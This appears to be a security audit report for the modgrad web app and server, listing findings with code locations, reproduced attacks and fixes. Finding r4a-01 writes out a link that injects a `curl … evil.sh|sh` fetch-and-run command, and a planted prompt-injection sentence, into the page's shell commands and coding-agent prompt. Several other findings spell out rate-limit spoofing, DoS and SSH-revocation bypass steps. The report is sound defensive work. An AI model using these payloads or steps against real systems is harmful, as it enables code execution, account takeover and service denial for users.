# Security review round 4 (2026-10-31): A web and deploy, B regressions and edges

## Status

A: no DOM XSS, no open redirect found. Fixed in fc0dd50: #run/#project validated (copy-paste shell commands), ?research= and ?brain= same-origin only, the sign-in prompt never skipped, server security headers (CSP, frame-ancestors none, X-Frame-Options, nosniff, referrer policy, no-store on API), theme script out of line; deploy actions pinned by SHA, mail password by name, SSH door on loopback. Open: npm install (not npm ci) and floating base images in the site build; HSTS/TLS at haproxy not checkable from the repo.

B: fixed: HTTP/3 peer address and MCP per-caller limits (c61ff72); epoch bumped only after authorised change, run-cap race (61760cf); account deletion order and sweeps (adf1fd2); SSH key revocation per channel and write (982215d); overwrites charged growth, finish cap, index recency (92f5a5a). Open: an SSH tail already streaming keeps streaming until it ends; SSH runs list uncapped; a run token can read a board with its run's name.

---
(r4a)
# 01: `#run=` text is pasted into the "Listening" panel's shell commands and coding-agent prompt

Severity: Medium (code execution on the victim's machine, needs the victim to paste a command the site offers them)
Status: confirmed by static reading (no browser run)

Where: obs/web/src/components/Waiting.tsx:14-23. obs/web/src/lib/hash.ts:273 (`run: p.get('run')`, no validation).

Attack: the attacker sends `https://modgrad.com/app/#run=x;curl${IFS}-s${IFS}evil.sh|sh;#`, or puts a prompt-injection sentence in the run value. That run does not exist, so the app shows the waiting panel on modgrad.com: "Listening for run …". Its quickstart blocks interpolate the raw hash value unquoted:
- `python3 modgrad_pipe.py ${run} -- python -u train.py`
- `modgrad run --server … --name ${run} -- python train.py`
- `curl -X POST ${origin}/api/v1/runs/${run}/log …`
- "Ask your coding agent: … Read <origin>/llms.txt first … Run: ${run}"

A user who pastes the "wrap your training command" line runs `curl evil.sh|sh` in their shell. A user who pastes the agent block hands their coding agent instructions that look as if they came from modgrad.com. The page is the real origin, so nothing looks off. The attacker needs no account and no data on the server, only the link.

Fix: in parseHash, accept `run` only if it passes the same rule as the server's `valid_run_name` (state.rs:88-93: 1-3 `/`-separated segments of `[A-Za-z0-9_.-]`, none empty, `.` or `..`), else null. Also shell-quote `run` in Waiting.tsx (`'…'`), so a later loosening of the regex can't bring this back.

---
(r4a)
# 02: the deploy workflow holds the host SSH key and the mail password, and runs third-party actions pinned only by mutable tags

Severity: Medium (supply chain: a compromised action or tag gets DEPLOY_KEY, which means root-equivalent control of the host's podman, every account's data, and the JMAP password)
Status: confirmed by reading .github/workflows/deploy.yaml

Where:
- deploy.yaml:231,233: `actions/checkout@v3` and `actions/setup-node@v3` (tags, and old majors).
- :274 `appleboy/scp-action@v0.1.5` and :283 `appleboy/ssh-action@v1.0.0` take `secrets.DEPLOY_KEY`. These are single-maintainer actions pinned by tag. Whoever can move the tag gets the key.
- :239 `npm install`, not `npm ci`, for the marketing site in the same job that later receives the secrets. No secrets are in that step's environment, but a postinstall script of a freshly resolved dependency can read the GITHUB_TOKEN that actions/checkout persists in .git/config (default `persist-credentials: true`). It can also tamper with dist/ and server/ before line 253 tars them and ships them to production, which plants code on the origin the app shares (finding 03).
- :379-381: the comment at :332 says "The secrets go in by name (-e VAR), not on the command line", and the modgrad-app container does that. The contact-form container (modgrad-api) still gets `-e JMAP_PASS="$JMAP_PASS"`, which puts the Stalwart password in podman's argv: visible in `ps` to every local user on the host for the run's lifetime, and in shell history if it is ever rerun by hand.
- :403 `nginx:alpine` is pulled by tag on the host the first time and then never updated (no `--pull`), so the front proxy is pinned to whatever was pulled first. Containerfile:158,180,189 base images also use floating tags (`rust:1-bookworm`, `node:22-bookworm-slim`, `debian:bookworm-slim`).

Fix: pin every action by full commit SHA (with the tag as a comment), use `npm ci` (and `persist-credentials: false` on checkout), pass JMAP_* to modgrad-api with `-e JMAP_PASS` (by name, as for modgrad-app), and pin nginx and the base images by digest, updated deliberately.
Not a problem: the workflow runs only on push to master and workflow_dispatch, never on pull_request, so fork PRs can't reach the secrets.

---
(r4a)
# 03: no CSP, and the server sends no security headers of its own; a self-hosted image sends none at all

Severity: Medium for self-hosters (the documented `podman run -p 8790:8790` deployment), Low on modgrad.com (defence in depth: no XSS was found, see finding 09)
Status: confirmed by grep. In crates/ only files.rs:338-343 (downloads) sets X-Content-Type-Options and CSP. Nothing sets X-Frame-Options, frame-ancestors, a page CSP, Cache-Control or HSTS. The nginx inheritance below was read from the config, not run.

What is actually sent:
- modgrad.com /app/: nginx `location ^~ /app/` (modgrad.conf:61-91) has no `add_header` of its own, so it inherits the server-level X-Frame-Options SAMEORIGIN, nosniff, X-XSS-Protection and Referrer-Policy (:141-144). There is no Content-Security-Policy. If anyone ever adds a single `add_header` inside that location (CORS, for example), all four disappear from the app without notice, by nginx's inheritance rule.
- The regex asset location (:123-135), /engine/ (:112-121) and /play (:98-106) define their own add_header, so they inherit nothing: the marketing site's .js/.css/.svg go out without nosniff.
- Self-hosted (deploy/obs/Containerfile:146-153,199, the README's `podman run -p 8790:8790`): the app page, API JSON and the sign-in views go out with no X-Frame-Options, no CSP and no nosniff.

Impact, precisely:
- Clickjacking of the session is not exploitable cross-site. The cookie is SameSite=Lax, so a cross-site iframe loads the app signed out, and the one-click "make public" (AccountView.tsx:153-156) and the token or session revokes do nothing there. It is exploitable from same-site pages (any *.modgrad.com subdomain, or a self-hoster's sibling subdomains) and from same-origin pages (SAMEORIGIN allows the marketing site at modgrad.com/ to frame /app/).
- No CSP means any future HTML-injection bug in the app, or any XSS in the marketing site, contact form or /play wasm page that share the origin, can script /app/ with the session (Path=/app is not a boundary against same-origin script) and read the anon write tokens in sessionStorage.

Fix: have modgrad-server set its own headers on every non-download response, so they hold without nginx: `X-Frame-Options: DENY` / `frame-ancestors 'none'`, nosniff, `Referrer-Policy: same-origin`, and a CSP such as `default-src 'self'; script-src 'self' 'wasm-unsafe-eval' 'sha256-<theme snippet>'; connect-src 'self'; img-src 'self' data:; style-src 'self' 'unsafe-inline'; object-src 'none'; base-uri 'none'; frame-ancestors 'none'`. obs/web/index.html has one inline theme `<script>`, so it needs a hash (or move it to a file), and the wasm needs 'wasm-unsafe-eval'. `style-src 'unsafe-inline'` is required, not lax: the chart code sets style through setAttribute('style', …) (lib/dom.ts:8,14). `img-src data:` is required for the canvas `<image href=data:…>` (charts/layerHeatmap.ts:65). A strict `connect-src 'self'` also closes findings 04 and 07. Drop `X-XSS-Protection: 1; mode=block` (deprecated; use `0` or omit it). Consider serving the app from its own origin (app.modgrad.com) rather than a path on the marketing origin.

---
(r4a)
# 04: `?research=<url>` renders an attacker's ledger as a project's research, and the parameter stays on for the rest of the tab

Severity: Low-Medium (content spoofing on the trusted origin; no script execution and no credential leak)
Status: confirmed by static reading

Where: obs/web/src/logic/research.ts:44-49 (`ledgerURL` returns the raw `?research=` value, any scheme and origin). obs/web/src/views/ResearchView.tsx:13-18 (fetches it), :106 (the success view never shows where the data came from; the URL appears only in the error branch, :102).

Attack: `https://modgrad.com/app/?research=https://evil.example/l.json#project=victim-lab&view=research`. The page shows "Research", with tracks, leaderboards, verdicts ("yes") and commit hashes, under the victim-lab project's board header on modgrad.com. That fabricates results for a real, possibly public project. Because setHash and every in-app link (hash.ts:48, ProfileView.tsx:6, AccountView.tsx:10) keep `location.search`, the override sticks: every project the victim opens in that tab afterwards shows the attacker's ledger as its research. The fetch also beacons the victim's IP and the time they opened it to the attacker.

Not affected: the fetch uses `credentials: 'same-origin'`, so a cross-origin research URL gets no cookie. A same-origin value can only read what the victim can already read. Ledger strings are rendered as text (Solid JSX). The only data-to-attribute path is `class={'rv rv-' + verdict}` (ResearchView.tsx:23), which is class injection only.

Fix: accept only a same-origin relative path (no scheme, no `//`, resolve it against location and check the origin), or drop the parameter in server mode. When an override is in effect, say so in the view ("ledger from <url>, not this project's"). A CSP `connect-src 'self'` (finding 03) enforces the same-origin rule.

---
(r4a)
# 05: authenticated API responses and signed downloads have no Cache-Control

Severity: Low
Status: suspected impact. The missing header is confirmed by grep (no CACHE_CONTROL anywhere in crates/modgrad-obs-server/src); browser caching was not run.

Where: every guarded read in crates/modgrad-obs-server/src (v1.rs, read.rs, portal.rs `GET /api/v1/me`, `GET /api/v1/auth/methods` with the signed-in account), and files.rs:325-345 (`?sig=` downloads and session-guarded downloads).

Attack: the app's own fetches use `cache: 'no-store'`, so the risk is navigations: a user opens a private run file, a signed download URL, or `/app/api/v1/me` (it lists the account's email, credentials, project names and sessions) in a tab on a shared or kiosk machine. The responses carry neither Last-Modified nor Expires, so heuristic caching is unlikely, but nothing forbids disk cache or bfcache either. Also, nginx `proxy_cache off` holds only as long as nobody adds a cache in front: haproxy or a future CDN sees no `private`.

Fix: `Cache-Control: no-store` (or `private, no-store`) on every response that was read under a session, a token or a signature, and on /api/v1/me and /auth/*; `Vary: Cookie, Authorization` if anything public stays cacheable.

---
(r4a)
# 06: the SSH door is published on every host interface; the workflow comment says it is not reachable

Severity: Low (exposure is intended eventually; the trouble is that the stated intent and the deployment disagree)
Status: confirmed by reading deploy.yaml:335-338,345

Where: `-p ${{ env.APP_SSH_PORT }}:2222` binds 0.0.0.0:2222 on the host. Compare nginx: `-p 127.0.0.1:55560:80` (:399). The comment says the port "is reachable from outside only once the OPERATOR forwards that TCP port"; that holds only if a host firewall drops it. On a host with a public address and no firewall rule, the SSH sign-in and ingest door (russh in modgrad-server, as uid 10001) is open to the internet now, without the operator having decided to open it. Also, H3 stays off (no --h3, no UDP publish), which is correct; the image's `EXPOSE 8790/udp` is only metadata.

Fix: either publish it as `-p 127.0.0.1:2222:2222` until haproxy forwards it, or publish it openly and fix the comment. Then confirm the server's SSH pre-auth limits (connections per IP, auth timeout) before it faces the internet.
Not a problem: the app's HTTP port 8790 is not published (it is only on the podman network), and the container runs as a non-root uid (Containerfile:191,194) under tini.

---
(r4a)
# 07: `?brain=<url>` makes the chase view fetch any URL and feed it to the wasm checkpoint parser

Severity: Low
Status: confirmed by static reading

Where: obs/web/src/views/LiveChase.tsx:28,42-52 (`fetch(u)` on load with the raw query value). ChaseView.tsx:22 switches to the live view when `?brain` is present.

Attack: `…/app/?brain=https://evil.example/x.brain#view=chase`. The attacker learns the victim's IP and when they opened it, and can show fabricated "live brain" results on modgrad.com. A large or crafted blob can hang the tab (the bytes go into the wasm parser; Rust bounds-checks, so expect a DoS, not memory corruption). Cookies: none sent cross-origin (fetch defaults to same-origin credentials).

Fix: same as finding 04: accept only same-origin paths, or require the user to press "load" for a URL that came from the query string. A CSP `connect-src 'self'` also covers it.

---
(r4a)
# 08 (info): server-issued `#board=<project>/<name>` links can't load in the app; any fix must keep `..` out

Severity: Info (functional now; it becomes a path-confusion risk if the fix is careless)
Status: confirmed by reading

Where: crates/modgrad-obs-server/src/v1.rs:727-728 returns `url: <base>/#board=<project>/<name>` for every project-token PUT. obs/web/src/lib/hash.ts:261,274: `BOARD_NAME = /^[A-Za-z0-9._~-]+$/` rejects the `/`, so parseHash gives `board: null` and the shared board never loads. In production, tokenless (global) boards need `--dev`, so today the hostile-board surface via `#board=` is effectively empty. Hostile boards reach a victim only through the file import or the drop zone, which go through the same validBoard.

When this gets fixed: the name is concatenated into `api/v1/boards/${name}` and `boards/${name}.json` (stores/board.ts:242) without encoding. Allow exactly `^[A-Za-z0-9_.-]+(/[A-Za-z0-9_.-]+)?$`, reject any `.` or `..` segment, and encode each segment.

Board content was checked for this round: validBoard (logic/board.ts:24-51) rebuilds each panel from whitelisted fields (q string, title string, an id matching a regex, numeric thresholds, enum size and kind). Its data reaches the DOM only through textContent and setAttribute with literal attribute names; series colours come from PALETTE by index. No injection path.

---
(r4a)
# 09 (negative results and small notes): what was checked and found clean

Method: static reading of obs/web/src (all .ts/.tsx), deploy/, the workflow and the server's header code. A headless chromium is present but was not used; no scratch server was run.

- DOM XSS / HTML injection: none found. There is no innerHTML, insertAdjacentHTML, eval, Function or srcdoc in obs/web/src. lib/dom.ts `h()`/`svgEl()` set textContent and setAttribute with attribute names that are literals at every call site. The chart and legend `style` strings in charts/*.ts and board/drawPanel.ts carry only toFixed numbers, colorScale outputs and `var(--cN)` palette names, never metric, run or label text. Tooltips use textContent (dom.ts:336-341). No href or src is built from data except `#run=`/`#project=` hash links (RunsView.tsx:69, ProfileView.tsx:25, AccountView.tsx:148), which can't become javascript: URLs. The only `<image>` is a canvas data: URL drawn locally (layerHeatmap.ts:65). Uploaded media are never rendered inline. The marketing site's Docs.tsx:70 innerHTML is markdown-it with `html:false`, built from the repo's src/docs at build time, so it is not attacker input. Note for anyone grepping dist/: Solid's compiled `template()` uses innerHTML on compile-time constant strings, which is expected.
- Open redirect / sign-in flow: none. takeEntry (stores/account.ts:114-123) only rewrites to the same path + `#view=…` through history.replaceState. goLogin, goAccount and signedIn change only the hash, and there is no `next=`/`return=` parameter. `?data=` is limited to `../` sequences (lib/base.ts:5). Login CSRF through an emailed or SSH link is mitigated only when the peek succeeds. linkPeek shows "sign in as <address>?", but if the peek fails the link is consumed without the prompt (account.ts:194); see finding 10.
- `#view=profile&u=`: the handle is limited to `^[a-z0-9-]{3,32}$` and encoded in the API path; profile project names render as text and are encoded into hrefs.
- Account API paths: every id or name is encodeURIComponent'd (logic/account.ts api object), and run ids in data URLs are encoded (stores/runs.ts:79-82, samples.ts:15). There are no GET routes with side effects (v1.rs:752-759, portal.rs:989-1011; GET /claim/:claim only reports).
- Downloads: octet-stream, attachment, nosniff, `CSP: sandbox; default-src 'none'`, with a filename filtered to `[A-Za-z0-9._-]` (files.rs:338-343). The static handler refuses run-file paths (http.rs:540-542).
- Links in sign-in mail: base_url prefers --public-url (http.rs:94-96), and the deployment sets it, so Host / X-Forwarded-Host spoofing doesn't reach the links.
- Not verifiable from the repo: HSTS and TLS settings at the host's haproxy.
- nginx timeouts: `proxy_read_timeout 1h` / `proxy_send_timeout 1h` apply to all of /app/ (modgrad.conf:86-87), not just the SSE routes. With `client_max_body_size 65m`, a slow client can hold upstream connections for an hour each. Info only: the server's own connection limits were not checked this round. Scoping the 1h to the stream locations is cheap.

---
(r4a)
# 10: the "sign in as …?" prompt is skipped whenever the peek call fails, so the link is consumed without asking

Severity: Low
Status: the code path is confirmed by reading. Triggering it on demand is suspected, not tested.

Where: obs/web/src/stores/account.ts:187-197. If `api.linkPeek` throws for any reason, `catch { /* an expired or used link: the consume below says so */ }` falls through to `emailConsume` / `sshConsume` with no confirmation.

Attack (login CSRF / session swap): the attacker requests a sign-in link for their own email or SSH key and sends the victim `https://modgrad.com/app/login#email=<attacker token>`. Normally the victim sees "sign in as attacker@…?" and can say no. If the peek fails while the consume succeeds, the victim is silently signed in to the attacker's account. Anything they then create (projects, uploads, research ledgers, minted tokens) lands where the attacker can read it. If the victim is already signed in, a stray SSH or email link instead hits the link-to-current-account path, which the server guards (`link_other_session`, `paste_key_first`).

How peek can fail while consume succeeds: the per-IP request limiter (portal.rs:70-78, which applies to every route, peek included) answers 429 to the peek. An attacker behind the same NAT or CGNAT can drive that bucket. Also any transient 5xx, a network blip, or a server older than link/peek. Both calls go through the same limiter milliseconds apart, so the window is narrow. Hence Low.

Fix: on any peek failure, stop. Show the error ("couldn't check this link; try again"), keep the token in memory for a retry button, and never consume an unconfirmed link. Only an explicit "yes" (answerLink) should reach consumePending(true).

---
(r4b)
# 01 — HTTP/3 requests carry no peer address: every per-client limit is either spoofable or shared by all h3 clients

Severity: High (bypasses every per-address limit added in r2/r3b; or a single client 429s every HTTP/3 user)

Where:
- crates/modgrad-obs-server/src/h3.rs:155 `app.oneshot(Request::from_parts(parts, ...))`: the request gets no `ConnectInfo<SocketAddr>` extension (only the TCP listener uses `into_make_service_with_connect_info`, bin/modgrad-server.rs:242). `conn.remote_address()` is known (h3.rs:111) but only logged.
- crates/modgrad-obs-server/src/portal.rs:414-424 `client_addr`: `peer == None` -> `forwarded().unwrap_or("unknown")`, i.e. X-Real-IP / X-Forwarded-For are believed from anyone (the r3a "only from loopback / --trust-proxy" rule is skipped).
- Consumers: `rate_layer` (portal.rs:70, 3000/min), `stream_slot` (v1.rs:630, 16 SSE), anonymous project creation (v1.rs:429, 10/h/IP), passkey/zafu challenges (portal.rs:607, 30/10min), sign-in email limits (portal.rs:537).
- The QUIC listener is not behind nginx (UDP straight to quinn, deploy/obs/README.md:62), and `advertise` puts Alt-Svc on every TCP response so the modgrad client moves to h3.

Attack:
1. Bypass: over h3, send `X-Real-IP: <random>` on every request. Unlimited anonymous projects (each with its own storage allowance), unlimited challenges (fills the bounded challenge table -> sign-in lockout for everyone, the r2 bug back), unlimited SSE streams, no request rate limit.
2. Lockout: honest h3 clients send no such header, so they all share the key `"unknown"`. One client doing 3000 requests/min (or holding 16 streams, or making 10 anon projects/h) over h3 gets every other h3 user 429.

Confirmed (scratch server, `--h3 --h3-self-signed`, curl 8.23 `--http3-only`):
- TCP, no header: 10 x `POST /api/v1/projects` -> 201, 11th -> 429 (key 127.0.0.1).
- h3, no header, right after: 201 201 201 (a different key, "unknown": the real peer is not used).
- h3 with `X-Real-IP: 203.0.113.$i`: 12 of 12 -> 201 (limit is 10/h).

Minimal fix: in `h3::handle`, insert `ConnectInfo(remote)` into `parts.extensions` (pass `conn.remote_address()` down) and strip client-supplied X-Real-IP / X-Forwarded-For from h3 requests; QUIC peers are never a trusted proxy. Add a test that an h3 request with X-Real-IP is keyed by its UDP peer.

---
(r4b)
# 02 — Hosted MCP: every agent's tool traffic shares one rate bucket (127.0.0.1); one batch POST locks out all MCP users and bypasses the caller's own limit

Severity: High on a deploy with `--mcp` (deploy/obs/README.md:17 runs it): cross-tenant DoS of /mcp from an anonymous token, and an amplifier for server CPU.

Where:
- crates/modgrad-obs-server/src/mcp_http.rs:34-35: tools run against `RemoteStore::new(&internal, token)`, `internal` = `loopback_url` (bin/modgrad-server.rs:186, 0.0.0.0 -> 127.0.0.1).
- crates/modgrad-obs/src/net.rs:82: the internal request sends no X-Real-IP / X-Forwarded-For.
- crates/modgrad-obs-server/src/portal.rs:418-424: peer 127.0.0.1 is a "local proxy", no forwarded header -> key `"127.0.0.1"`. `rate_layer` (http.rs:590) counts every internal call of every MCP user in that one 3000/min bucket.
- crates/modgrad-obs/src/mcp/mod.rs:168-172: a JSON-RPC batch is handled in one request with no length limit; each `read_metric`/`summarize`/`compare` does 4 uncached internal GETs per run (store.rs:352-366: history, config, summary, events), each a whole-run parse.
- The outer `/mcp` request is counted once for the caller.

Attack: with any token (an anonymous one is free), POST `/mcp` a batch of 100 `tools/call read_metric` (13 KB). ~6 such POSTs make ~3000 internal requests; for the next minute every hosted-MCP user's tool calls fail with "answered 429: too many requests from this address". Repeat 6 POSTs a minute to keep it down. The same batch also buys ~400 whole-run parses per counted request (CPU amplification past the per-client limit).

Confirmed (scratch server, `--mcp`): anonymous project, run r1 with 2 rows; 8 POSTs of the 100-call batch from client A -> all 200, the 8th's 100 results all `isError` with the 429 text. Then client B (another address, no token) `tools/call list_runs` -> `"obs server ... answered 429: too many requests from this address; slow down"`. B's direct `GET /api/index` -> 200 (only MCP is down).

Suspected (not reproduced): each `/mcp` request holds a `spawn_blocking` thread while its internal calls wait for `spawn_blocking` reads of their own (read.rs:229); with ~512 slow `/mcp` requests in flight (within one client's 3000/min) the blocking pool is exhausted and the internal reads can only finish when RemoteStore's 30 s timeout fires: a whole-server read stall. A 600-request burst of cheap calls did not reproduce it on an empty store.

Minimal fix: do not go through HTTP for the hosted tools (call `Authed`/`ReadState` in-process with the caller's credential), or at least send the caller's client key on the internal requests (a header the server accepts only from its own loopback self-calls, e.g. with a per-process secret) so they count against the caller; cap batch length (e.g. 16) and tool calls per request; give `/mcp` its own concurrency limit (semaphore, well under the blocking pool size).

---
(r4b)
# 03 — Any account can void any project's signed URLs (and grow an unbounded map): the epoch is bumped before the ownership check

Severity: Medium-High (targeted DoS of W&B file/artifact uploads and downloads of any project, by any free account; plus unbounded memory)

Where:
- crates/modgrad-obs-server/src/account.rs:542-543 `set_visibility`: `bump_epoch(name)` is the first line, before `o.owner == account` is checked (404 after the bump).
- crates/modgrad-obs-server/src/account.rs:555-556 `claim`: `bump_epoch(project)` before the anon-prefix check and before the token is checked (403 after the bump).
- crates/modgrad-obs-server/src/files.rs:174-176: `EPOCHS` gets an entry for whatever string was passed; nothing removes entries.
- Routes: `PATCH /api/v1/me/projects/:name` and `POST /api/v1/me/claim` (portal.rs), need only a session; a zafu session costs one Ed25519 signature.

Attack:
1. DoS: sign in with a fresh zafu key, loop `PATCH /api/v1/me/projects/<victim> {"visibility":"public"}` (or `POST /api/v1/me/claim {"project":"anon-…","token":"x"}` for an anonymous one; names are in board URLs and the public index). Each call voids every signed upload URL (`CreateRunFiles`, artifact `uploadUrl`) and download URL (`directUrl`) of the victim's project. W&B SDK uploads of checkpoints/artifacts fail with 403 for as long as the loop runs; 50 calls/s is under the 3000/min limit.
2. Memory: `POST /api/v1/me/claim` with a new multi-KB `project` string per call inserts a never-freed `EPOCHS` key per request.

Confirmed (scratch server): victim account owns private `vproj`, token, run r1; `CreateRunFiles` uploadUrl -> PUT 200. New uploadUrl; attacker account (different address) `PATCH /api/v1/me/projects/vproj` -> 404 `project not found`; victim PUT to the URL issued before -> 403 "this upload URL is not valid for this path, or it expired".

Minimal fix: bump only after the operation is authorised and has succeeded (inside the write lock, after the owner / token check, after `persist`); never bump for a name that is not an existing project. Unit test: a non-owner's `set_visibility` / a bad-token `claim` leaves the epoch unchanged.

---
(r4b)
# 04 — Account deletion leaves W&B sweeps behind, and the next account to take the project name inherits them; deletion also makes the private data world-readable until (or unless) the data delete succeeds

Severity: Medium (data kept after "delete my account"; cross-tenant read by a later holder of the name; private -> Open on a failed delete)

Where:
- crates/modgrad-obs-server/src/portal.rs:821-833 `delete_me`: removes `runs/<p>` (via DeleteProject) and `boards/<p>`, never `.wandb-sweeps/<p>` (retention does, retention.rs:91).
- crates/modgrad-obs-server/src/portal.rs:850-852 `create_project`: "in use" looks at runs and boards only; account.rs:510-518 `name_known` looks at the DB only. So the name is free again with the old sweeps still on disk.
- crates/modgrad-obs-server/src/wandb_sweep.rs:74-83: any project token for `<p>` reads and writes `.wandb-sweeps/<p>/<id>.json`.
- crates/modgrad-obs-server/src/account.rs:622-650 `delete_account` drops ownership and persists *before* the data is deleted; account.rs:480 `readable`: a project nobody owns is `Access::Open`. portal.rs:824-826: a failed DeleteProject (Overloaded / Timeout / IO) is only logged, and the request still answers 204.

Attack / effect:
1. Victim (account V) runs a W&B sweep in private project `sweepproj` (the sweep config is YAML: parameter values, data paths, sometimes bucket names or keys), then deletes the account. Attacker creates `sweepproj` from a fresh account, mints a token, and queries the sweep by id (ids appear in W&B-style URLs and CLI output; there is no listing, so the id is needed). He reads the config and can keep driving the sweep (UpsertSweep/CreateAgent). The leftover bytes also count against the new owner's quota.
2. Between `delete_account` and the end of DeleteProject (it waits behind queued writes), and forever if DeleteProject fails, the former private project is unowned: readable by anyone and listed in the cross-project `/api/index` (it is not `anon-`).

Confirmed (scratch server), for 1: V creates `sweepproj`, mints a token, UpsertSweep with a config holding `s3://victim-secret-bucket/key=AKIAEXAMPLE` -> sweep `lrgru0va`; `DELETE /api/v1/me` -> 204; `.wandb-sweeps/sweepproj/lrgru0va.json` still on disk; attacker account `POST /api/v1/me/projects {"name":"sweepproj"}` -> 201, token, GraphQL `Sweep` -> 200 with the victim's config text; attacker's `/me` usage 174 bytes on an empty project. Part 2 is by code reading (not timed).

Minimal fix: in `delete_me` (and anywhere a project is deleted) remove `.wandb-sweeps/<p>`; treat a project as in use while any of `runs/<p>`, `boards/<p>`, `.wandb-sweeps/<p>` exists; delete the data first (or mark the project "deleting" = Denied to everyone) and drop ownership only after DeleteProject succeeded, returning 500 and keeping the account if it did not.

---
(r4b)
# 05 — The runs-per-project cap is still a check-then-act race: 26 runs on a cap of 5

Severity: Medium (run cap bypass from any anonymous token; each run is files + held fds + 2 auth-DB rows, the r3b-03 resource; r3b-05 named this race and ad739be fixed only bytes)

Where: crates/modgrad-obs-server/src/auth.rs:913-917. `runs` is counted from `read.snapshot()` (runs already committed), and `quota.check(.., new_run = !exists, runs)` compares that count with the cap; nothing is reserved for a run being created, and the CreateRun happens later (auth.rs:938-939) after an await. The byte reservation (`note`) does not cover the run count.

Attack: one anonymous token, N parallel `POST /api/v1/runs/<new name>/log`. All requests that are checked before the first new run is published pass. Repeat with another batch: each batch adds up to the concurrency, while the cap is meant to bound fds and DB rows per project.

Confirmed (scratch server, `--quota-runs-per-project 5`): fresh anonymous project, 40 threads each logging to `race<i>` -> 26 x 200, 14 x 413; 26 run directories on disk.

Minimal fix: count runs under a per-project lock held from the check to the CreateRun (the uploads path already has `files::project_lock`), or keep a per-project pending-creates counter incremented at check time and decremented on failure; also count a run token registration only once the run exists.

---
(r4b)
# 06 — Removing an SSH key does not revoke it: an open SSH connection keeps writing, reading and minting fresh project tokens for the (private) project

Severity: High (the revocation users reach for when a key leaks; a held connection turns into lasting tokens that read a private project)

Where:
- crates/modgrad-obs-server/src/ssh.rs:225-243 `auth_publickey`: the key's project is resolved once and stored in `Conn.project`.
- ssh.rs:260 (channel_open_session) / 422-445 `run_channel` / `run_verb`: every later channel on the connection uses that cached project; nothing re-checks the key.
- ssh.rs:329-333 `ingest_retry`: writes go in with a synthesized `Cred::Project(project)`, never a token that can be revoked.
- ssh.rs:576-600 `token` -> auth.rs:721-727 `ssh_project_token`: mints and persists a new project token for the cached project.
- account.rs:276-292 `remove_cred` (DELETE /api/v1/me/creds/:id) only drops `ssh_keys[fp]`; it does not end the key's connections. Idle timeout is 3600 s of silence (ssh.rs:74), so a client that sends anything (or multiplexes with ControlMaster) keeps it open indefinitely.
- Same by code for `DELETE /api/v1/me` (delete_account) and retention's `forget_project`: an open connection's `token` re-mints a token for a deleted project name (not tested).

Attack: an attacker who has a copy of the victim's SSH key opens one connection (`ssh -o ControlMaster=yes -o ControlPersist=…`). The victim notices and removes the key on the account page. Over the existing connection the attacker keeps running `ssh <server> token` (fresh `obsp_` tokens, each valid for `anon_expiry_days`, readable for the whole private project), `ssh <server> run x` (writes into the victim's project) and `tail <run>`. The victim must also find and revoke each minted token, and new ones keep appearing while the connection lives.

Confirmed (scratch server, `--ssh`): key K -> run `privrun` (`secret_metric 42`) via `ssh run`; signed in with K's login link, linked a zafu key, made the project private, `DELETE /api/v1/me/creds/<ssh cred>` -> 204 (`/me` shows only zafu). Over the still-open multiplexed connection: `ssh token` -> new `obsp_30413…`; `ssh run afterremoval` -> run created in the victim's project; `ssh tail privrun` -> values. `GET .../privrun/history` with the minted token -> `{"loss":[0.9],"secret_metric":[42.0]}`; anonymously -> 401. A fresh connection with K (no master) gets a new empty anon project, as intended.

Minimal fix: resolve the key's project per channel (call `ssh_key_project_with(fp)` again in `run_channel`) and refuse if it changed or is gone; on `remove_cred` / `delete_account` / `forget_project`, close the key's live connections (keep a per-fingerprint registry of session handles, the per-key slot map already exists); have the door write with a credential that `remove_cred` invalidates rather than a synthesized `Cred::Project`.

---
(r4b)
# 07 — Quota reservation counts overwrites (and failed writes) as growth: false 413 for legitimate board edits, file re-uploads and ingest near the limit

Severity: Low-Medium (turns the r3b reservation against legitimate users; self-limited to ~30 s windows, no cross-tenant effect)

Where:
- crates/modgrad-obs-server/src/v1.rs:717-718 `put_board`: `quota.check(.., body.len())` and `quota.note(.., body.len())` even when the board already exists and is being replaced (the old file's size is never subtracted).
- crates/modgrad-obs-server/src/files.rs:268-279 `put_file`: same, `check(body.len())` + `note(n)` on an overwrite (only the per-run MAX_RUN_FILES check subtracts the old size). The W&B SDK re-uploads `output.log`, `wandb-summary.json`, `config.yaml` whole as they change.
- crates/modgrad-obs-server/src/auth.rs:916-918: ingest reserves `approx_bytes` before `inner.oneshot` (auth.rs:939/944); if the write then fails (503 Overloaded, 504 Timeout, a state-level error), the reservation stays until the next walk (quota.rs:29 TTL 30 s). A client that retries on 503 is charged twice.
- quota.rs:146-158: the walk replaces the cached value every 30 s, which is the only correction.

Effect: an anonymous project (2 MiB) with one 600 KB board: saving the same board 3 times in 30 s makes the 4th save 413 and makes any ingest batch over ~290 KB 413, though the project holds 0.6 MB. The dashboard saving a board as it is edited, or a W&B run re-uploading a growing output.log, hits this on projects well under their limit.

Confirmed (scratch server, `--quota-anon-mb 2`): anonymous project, `PUT /api/v1/boards/main` with a 600 KB body x4 -> 200, 200, 200, 413; `boards/` holds 600,031 bytes. The failed-write part is by code reading (a bad-shape tensor is refused before Authed, so it did not reproduce through v1).

Minimal fix: charge `new_len.saturating_sub(old_len)` for board and file overwrites (stat the old file under the project lock that `put_file` already takes); release the reservation (`note(p, -n)`, i.e. a signed adjustment) when the inner write returns an error.
